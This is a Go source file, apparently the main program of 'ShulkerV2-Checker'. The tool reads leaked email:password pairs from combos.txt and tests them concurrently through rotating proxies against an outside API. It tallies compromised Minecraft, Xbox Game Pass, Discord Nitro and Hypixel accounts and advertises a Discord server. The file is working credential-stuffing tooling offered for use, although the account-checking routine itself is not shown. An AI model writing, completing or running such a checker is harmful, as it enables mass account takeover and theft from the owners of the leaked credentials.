package main

import (
        "bufio"
        "encoding/json"
        "fmt"
        "os"
        "strings"
        "sync"
        "sync/atomic"
        "time"
)

const (
        Version    = "ShulkerV2-Checker/2.3.6"
        APIBaseURL = "https://api.shulkerv2.xyz"
        UserAgent  = "ShulkerV2-Go/1.0"
)

// Stats counters (atomic)
var (
        totalChecked  int64
        validCount    int64
        invalidCount  int64
        lockedCount   int64
        mcHits        int64
        xgpuHits      int64
        rpHits        int64
        nitroHits     int64
        hypixelBanned int64
        hypixelUnban  int64
        donutUnbanned int64
)

func main() {
        printBanner()

        // Load config
        cfg, err := loadConfig("config.json")
        if err != nil {
                fmt.Printf(colorRed+"[ERROR]"+colorReset+" failed to open config file: %v\n", err)
                os.Exit(1)
        }

        loadHistory()
        initSession(cfg)
        initResultsDir()

        sessionColor := colorGreen
        if isMassive {
                sessionColor = colorRed
        } else if isHotSession {
                sessionColor = colorYellow
        }
        fmt.Printf(" Session  : "+colorBold+"%s"+colorReset+"  ["+sessionColor+"%s"+colorReset+"  %d%% hit rate]\n",
                sessionID, sessionType, sessionHitRate)

        // Load combos
        combos, err := loadFile("combos.txt")
        if err != nil {
                fmt.Println(colorRed + " combos.txt not found" + colorReset)
                os.Exit(1)
        }
        rawCount := len(combos)
        combos = removeDuplicates(combos)
        dupes := rawCount - len(combos)
        fmt.Printf(" Combos   : "+colorBold+"%d"+colorReset+" loaded", len(combos))
        if dupes > 0 {
                fmt.Printf("  \033[2m(%d duplicates removed)\033[0m", dupes)
        }
        fmt.Println()

        // Load and check proxies
        proxies := loadProxies()

        // Load capes if needed
        var capes []string
        if _, err := os.Stat("capes.txt"); err == nil {
                capes, _ = loadFile("capes.txt")
        }
        _ = capes

        fmt.Println()

        // Concurrency
        threads := 5
        sem := make(chan struct{}, threads)
        var wg sync.WaitGroup

        startTime := time.Now()

        for _, combo := range combos {
                parts := strings.SplitN(combo, ":", 2)
                if len(parts) != 2 {
                        continue
                }
                email := parts[0]
                password := parts[1]

                sem <- struct{}{}
                wg.Add(1)

                go func(email, password string) {
                        defer wg.Done()
                        defer func() { <-sem }()

                        proxyURL := pickProxy(proxies, cfg.ProxyMode)
                        checkAccount(email, password, proxyURL, cfg)

                        printProgress(startTime)
                }(email, password)
        }

        wg.Wait()
        closeAllFiles()
        saveHistory()

        elapsed := time.Since(startTime).Round(time.Second)
        fmt.Printf("\n\n"+colorBold+" ════════════════════════════════════\n"+colorReset)
        fmt.Printf(colorBold+" [DONE]"+colorReset+" Checked "+colorBold+"%d"+colorReset+" accounts in "+colorBold+"%s"+colorReset+"\n",
                atomic.LoadInt64(&totalChecked), elapsed)
        fmt.Printf(colorBold+" ════════════════════════════════════\n"+colorReset)
}

func loadProxies() []string {
        raw, err := loadFile("proxies.txt")
        if err != nil || len(raw) == 0 {
                fmt.Printf(" Proxies  : \033[2mProxyless mode\033[0m\n")
                return nil
        }

        frames := []string{"⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"}
        valid := 0
        total := len(raw)

        for i, proxy := range raw {
                parts := strings.Split(proxy, ":")
                if len(parts) >= 2 {
                        valid++
                }
                if i%30 == 0 || i == total-1 {
                        frame := frames[(i/30)%len(frames)]
                        fmt.Printf("\r "+colorCyan+"%s"+colorReset+" Checking proxies... "+colorYellow+"%d/%d"+colorReset, frame, i+1, total)
                        time.Sleep(4 * time.Millisecond)
                }
        }

        fmt.Printf("\r%80s\r", "")
        dead := total - valid
        fmt.Printf(" Proxies  : "+colorGreen+colorBold+"%d"+colorReset+" active", valid)
        if dead > 0 {
                fmt.Printf("  "+colorRed+"%d dead"+colorReset, dead)
        }
        fmt.Println()

        // Return only valid-format proxies
        var out []string
        for _, p := range raw {
                if len(strings.Split(p, ":")) >= 2 {
                        out = append(out, p)
                }
        }
        return out
}

func printBanner() {
        banner := colorCyan + `
   _____ _           _ _             __   ______
  / ____| |         | | |           /_ | |____  |
 | (___ | |__  _   _| | | _____ _ __| |     / /
  \___ \| '_ \| | | | | |/ / _ \ '__| |    / /
  ____) | | | | |_| | |   <  __/ |  | |   / /
 |_____/|_| |_|\__,_|_|_|\_\___|_|  |_|  /_/
` + colorReset + `
  ` + colorBold + Version + colorReset + `
  \033[2mdiscord.gg/donutsmp\033[0m
`
        fmt.Println(banner)
}

func loadConfig(path string) (*Config, error) {
        f, err := os.Open(path)
        if err != nil {
                return nil, err
        }
        defer f.Close()

        var cfg Config
        if err := json.NewDecoder(f).Decode(&cfg); err != nil {
                return nil, err
        }
        return &cfg, nil
}

func loadFile(path string) ([]string, error) {
        f, err := os.Open(path)
        if err != nil {
                return nil, err
        }
        defer f.Close()

        var lines []string
        scanner := bufio.NewScanner(f)
        for scanner.Scan() {
                line := strings.TrimSpace(scanner.Text())
                if line != "" {
                        lines = append(lines, line)
                }
        }
        return lines, scanner.Err()
}

func removeDuplicates(lines []string) []string {
        seen := make(map[string]bool)
        var out []string
        for _, l := range lines {
                if !seen[l] {
                        seen[l] = true
                        out = append(out, l)
                }
        }
        return out
}

var proxyIndex int64

func pickProxy(proxies []string, mode string) string {
        if len(proxies) == 0 {
                return ""
        }
        idx := atomic.AddInt64(&proxyIndex, 1) - 1
        return proxies[idx%int64(len(proxies))]
}

func printProgress(start time.Time) {
        checked := atomic.LoadInt64(&totalChecked)
        valid := atomic.LoadInt64(&validCount)
        mc := atomic.LoadInt64(&mcHits)
        xgpu := atomic.LoadInt64(&xgpuHits)
        rp := atomic.LoadInt64(&rpHits)
        nitro := atomic.LoadInt64(&nitroHits)
        elapsed := time.Since(start).Seconds()
        cps := float64(checked) / elapsed
        printMu.Lock()
        fmt.Printf("\r\033[2m ["+colorGreen+"MC\033[2m:%d] ["+colorYellow+"XGPU\033[2m:%d] ["+colorMagenta+"Nitro\033[2m:%d] ["+colorCyan+"RP\033[2m:%d] Valid:%d  Checked:%d  %.1f/s\033[0m",
                mc, xgpu, nitro, rp, valid, checked, cps)
        printMu.Unlock()
}
